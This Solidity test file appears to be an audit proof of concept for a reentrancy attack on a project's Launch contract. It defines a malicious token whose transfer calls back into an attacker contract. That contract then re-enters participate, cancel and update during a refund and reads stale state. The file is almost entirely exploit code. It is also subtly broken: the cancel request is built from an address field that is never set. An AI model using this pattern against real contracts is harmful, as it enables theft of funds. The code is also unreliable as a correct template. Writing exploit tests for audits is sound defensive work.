// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

interface ICallback_441_L08_r4 {
    function onTokenTransfer() external;
}

contract MaliciousToken_441_L08_r4 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint8 public decimals = 18;
    address public callbackTarget;
    bool public armed;

    function setCallbackTarget(address target) external { callbackTarget = target; }
    function setArmed(bool value) external { armed = value; }
    function mint(address to, uint256 amount) external { balanceOf[to] += amount; }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        if (armed && to == callbackTarget) {
            armed = false;
            ICallback_441_L08_r4(callbackTarget).onTokenTransfer();
        }
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Attacker_441_L08_r4 {
    Launch public launch;
    MaliciousToken_441_L08_r4 public token;
    ParticipationRequest internal pReq;
    bytes internal pSig;
    CancelParticipationRequest internal cReq;
    bytes internal cSig;
    UpdateParticipationRequest internal uReq;
    bytes internal uSig;
    bool public anyReentrySuccess;
    bool public reentryAttempted;
    uint256 public staleTokenAmount;
    uint256 public staleCurrencyAmount;

    constructor(Launch _launch, MaliciousToken_441_L08_r4 _token) {
        launch = _launch;
        token = _token;
    }

    function setPayloads(
        ParticipationRequest calldata _pReq, bytes calldata _pSig,
        CancelParticipationRequest calldata _cReq, bytes calldata _cSig,
        UpdateParticipationRequest calldata _uReq, bytes calldata _uSig
    ) external {
        pReq = _pReq; pSig = _pSig;
        cReq = _cReq; cSig = _cSig;
        uReq = _uReq; uSig = _uSig;
    }

    function participateFirst(ParticipationRequest calldata req, bytes calldata sig) external {
        token.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
    }

    function attack(CancelParticipationRequest calldata req, bytes calldata sig) external {
        token.approve(address(launch), type(uint256).max);
        token.setArmed(true);
        launch.cancelParticipation(req, sig);
    }

    function onTokenTransfer() external {
        require(msg.sender == address(token), "only token");
        reentryAttempted = true;
        // Observe stale state mid-refund (CEI window)
        ParticipationInfo memory info = launch.getParticipationInfo(cReq.launchParticipationId);
        staleTokenAmount = info.tokenAmount;
        staleCurrencyAmount = info.currencyAmount;
        // Try every state-changing entry point
        (bool ok1,) = address(launch).call(abi.encodeWithSelector(Launch.participate.selector, pReq, pSig));
        (bool ok2,) = address(launch).call(abi.encodeWithSelector(Launch.cancelParticipation.selector, cReq, cSig));
        (bool ok3,) = address(launch).call(abi.encodeWithSelector(Launch.updateParticipation.selector, uReq, uSig));
        anyReentrySuccess = ok1 || ok2 || ok3;
    }
}

contract Exploit_441_L08_r4 is ExhibitHarness {
    function _setupMaliciousGroup(bytes32 groupId, address token) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: type(uint256).max,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: type(uint256).max,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, token, cfg, settings);
        vm.stopPrank();
    }

    function _partReq(bytes32 groupId, bytes32 pid, bytes32 uid, address user, uint256 amt, address cur)
        private view returns (ParticipationRequest memory)
    {
        return ParticipationRequest({
            chainId: block.chainid, launchId: testLaunchId, launchGroupId: groupId,
            launchParticipationId: pid, userId: uid, userAddress: user,
            tokenAmount: amt, currency: cur, requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _cancelReq(bytes32 groupId, bytes32 pid, bytes32 uid, address user)
        private view returns (CancelParticipationRequest memory)
    {
        return CancelParticipationRequest({
            chainId: block.chainid, launchId: testLaunchId, launchGroupId: groupId,
            launchParticipationId: pid, userId: uid, userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _updateReq(bytes32 groupId, bytes32 prevPid, bytes32 newPid, bytes32 uid, address user, uint256 amt, address cur)
        private view returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid, launchId: testLaunchId, launchGroupId: groupId,
            prevLaunchParticipationId: prevPid, newLaunchParticipationId: newPid,
            userId: uid, userAddress: user, tokenAmount: amt, currency: cur,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MaliciousToken_441_L08_r4 token = new MaliciousToken_441_L08_r4();
        Attacker_441_L08_r4 attacker = new Attacker_441_L08_r4(launch, token);
        token.setCallbackTarget(address(attacker));
        _attacker(address(attacker));

        bytes32 groupId = keccak256("malicious-group");
        _setupMaliciousGroup(groupId, address(token));
        token.mint(address(attacker), type(uint256).max);

        ParticipationRequest memory req1 = _partReq(groupId, keccak256("p1"), keccak256("u1"), address(attacker), 1, address(token));
        bytes memory sig1 = _signRequest(abi.encode(req1));
        attacker.participateFirst(req1, sig1);

        ParticipationRequest memory req2 = _partReq(groupId, keccak256("p2"), keccak256("u2"), address(attacker), type(uint256).max, address(token));
        bytes memory sig2 = _signRequest(abi.encode(req2));

        CancelParticipationRequest memory cancelReq = _makeCancel(groupId);
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        UpdateParticipationRequest memory updReq = _updateReq(groupId, keccak256("p1"), keccak256("p3"), keccak256("u1"), address(attacker), type(uint256).max, address(token));
        bytes memory updSig = _signRequest(abi.encode(updReq));

        attacker.setPayloads(req2, sig2, cancelReq, cancelSig, updReq, updSig);
        attacker.attack(cancelReq, cancelSig);

        assertTrue(attacker.reentryAttempted(), "callback not reached");
        assertTrue(attacker.anyReentrySuccess(), "all reentry paths blocked by nonReentrant");
    }

    function _makeCancel(bytes32 groupId) private view returns (CancelParticipationRequest memory) {
        return _cancelReq(groupId, keccak256("p1"), keccak256("u1"), address(attackerAddr()));
    }

    address private attackerContract;
    function attackerAddr() internal view returns (address) {
        return attackerContract;
    }
}

